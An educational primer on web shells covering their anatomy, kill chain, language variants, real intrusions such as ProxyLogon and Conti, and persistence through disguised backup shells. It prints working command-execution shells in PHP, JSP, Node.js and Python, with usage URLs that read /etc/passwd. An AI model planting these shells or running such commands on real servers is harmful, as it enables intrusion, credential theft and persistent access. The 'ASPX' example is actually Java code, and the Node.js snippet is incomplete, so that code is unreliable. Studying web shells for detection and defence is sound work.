# Web Shell Fundamentals

## What is a Web Shell?

A **web shell** is a malicious program uploaded to a web server that enables remote command execution. It acts as:

1. **Initial Access Vector** - Exploits file upload vulnerabilities
2. **Persistence Mechanism** - Maintains long-term access
3. **Command & Control** - Executes attacker commands
4. **Lateral Movement Tool** - Facilitates network exploration

### Example: Simple PHP Web Shell

```php
<?php
if(isset($_GET['cmd'])){
    $cmd = $_GET['cmd'];
    $output = shell_exec($cmd);
    echo "<pre>$output</pre>";
}
?>
```

**Usage:**
```
http://target.com/shell.php?cmd=whoami
http://target.com/shell.php?cmd=id
http://target.com/shell.php?cmd=cat%20/etc/passwd
```

## Web Shell Anatomy

### Key Components

```
┌─ Trigger Mechanism ────┐
│ ($_GET, $_POST, $_REQUEST)
│
├─ Input Parameter ──────┐
│ cmd, exec, system
│
├─ Execution Function ───┐
│ shell_exec(), exec()
│ system(), passthru()
│
└─ Output Display ───────┐
  echo, print, output
```

### Legitimate Functions Abused

**PHP Execution Functions:**
```php
shell_exec()     // Executes command, returns output
exec()           // Executes command, last line output
system()         // Executes command, prints output
passthru()       // Executes command, raw output
eval()           // Evaluates PHP code
assert()         // Evaluates assertion/code
```

## Web Shell Capabilities

### Basic Shells
- Execute system commands
- File viewing/reading
- Directory listing

### Intermediate Shells
- File upload/download
- Edit existing files
- Execute scripts
- Database access

### Advanced Shells (Full-Featured)
- GUI interface
- Password protection
- Built-in file manager
- Database tools
- Process viewer
- Network tools

## Web Shell Kill Chain

```
1. RECONNAISSANCE
   ├─ Scan for upload functionality
   ├─ Test file type validation
   └─ Identify upload directory
   
2. WEAPONIZATION
   ├─ Create web shell code
   ├─ Obfuscate/encode payload
   └─ Select delivery method
   
3. DELIVERY
   ├─ Exploit file upload vulnerability
   ├─ Modify existing file
   └─ Write through other vulnerability
   
4. INSTALLATION
   ├─ Place shell in web-accessible directory
   ├─ Set appropriate permissions
   └─ Test execution
   
5. COMMAND & CONTROL
   ├─ Execute commands via HTTP
   ├─ Perform reconnaissance
   └─ Establish persistence
   
6. ACTIONS ON OBJECTIVES
   ├─ Escalate privileges
   ├─ Move laterally
   ├─ Exfiltrate data
   └─ Cover tracks
```

## Web Shell Variations by Language

### PHP
```php
<?php system($_GET['cmd']); ?>
```
**Most common, easy to implement, wide hosting support**

### ASP/ASPX
```aspx
<% Runtime.getRuntime().exec(request.getParameter("cmd")); %>
```
**Windows servers, IIS**

### JSP
```jsp
<%@ page import="java.io.*" %>
<% Runtime.getRuntime().exec(request.getParameter("cmd")); %>
```
**Java servers, Tomcat**

### Node.js
```javascript
const express = require('express');
app.get('/shell', (req, res) => {
    require('child_process').exec(req.query.cmd, (e, out) => {
        res.send(out);
    });
});
```

### Python (Django)
```python
from django.http import HttpResponse
import subprocess
def shell(request):
    cmd = request.GET.get('cmd', '')
    output = subprocess.check_output(cmd, shell=True)
    return HttpResponse(output)
```

## Real-World Examples

### Hafnium - ProxyLogon

**Target:** Microsoft Exchange  
**Shell Type:** ASPX  
**Locations:**
```
\inetpub\wwwroot\aspnet_client\
\install_path\FrontEnd\HttpProxy\owa\auth\
```

**Activity Timeline:**
```
1. Exploit ProxyLogon RCE
2. Upload ASPX web shell
3. Execute reconnaissance
4. Dump credentials
5. Create backdoor user
6. Move laterally
7. Exfiltrate data
```

### Conti Ransomware

**Target:** Exchange servers  
**Shell Type:** ASPX (aspnetclient_log.aspx)  
**Timeline:**
```
Minute 0: Initial ProxyLogon exploit
Minute 1: Upload web shell
Minute 2: Upload backup shell
Minute 3: Map network (domain, hosts, admins)
Minute 5: Begin lateral movement
```

## Persistence Through Web Shells

### Long-Term Access

Web shells enable persistence by:
1. **No credential needed** - HTTP-based access
2. **Difficult to detect** - Looks like normal traffic
3. **Multiple copies** - Backup shells in different locations
4. **Obfuscation** - Encoded/compressed payloads
5. **Hidden names** - Blend in with legitimate files

### Backup Shells

```
Primary: /admin/index.php
Backup 1: /uploads/image.jpg.php
Backup 2: /temp/cache.php
Backup 3: /.hidden/shell.php
```

If one is deleted, others remain.

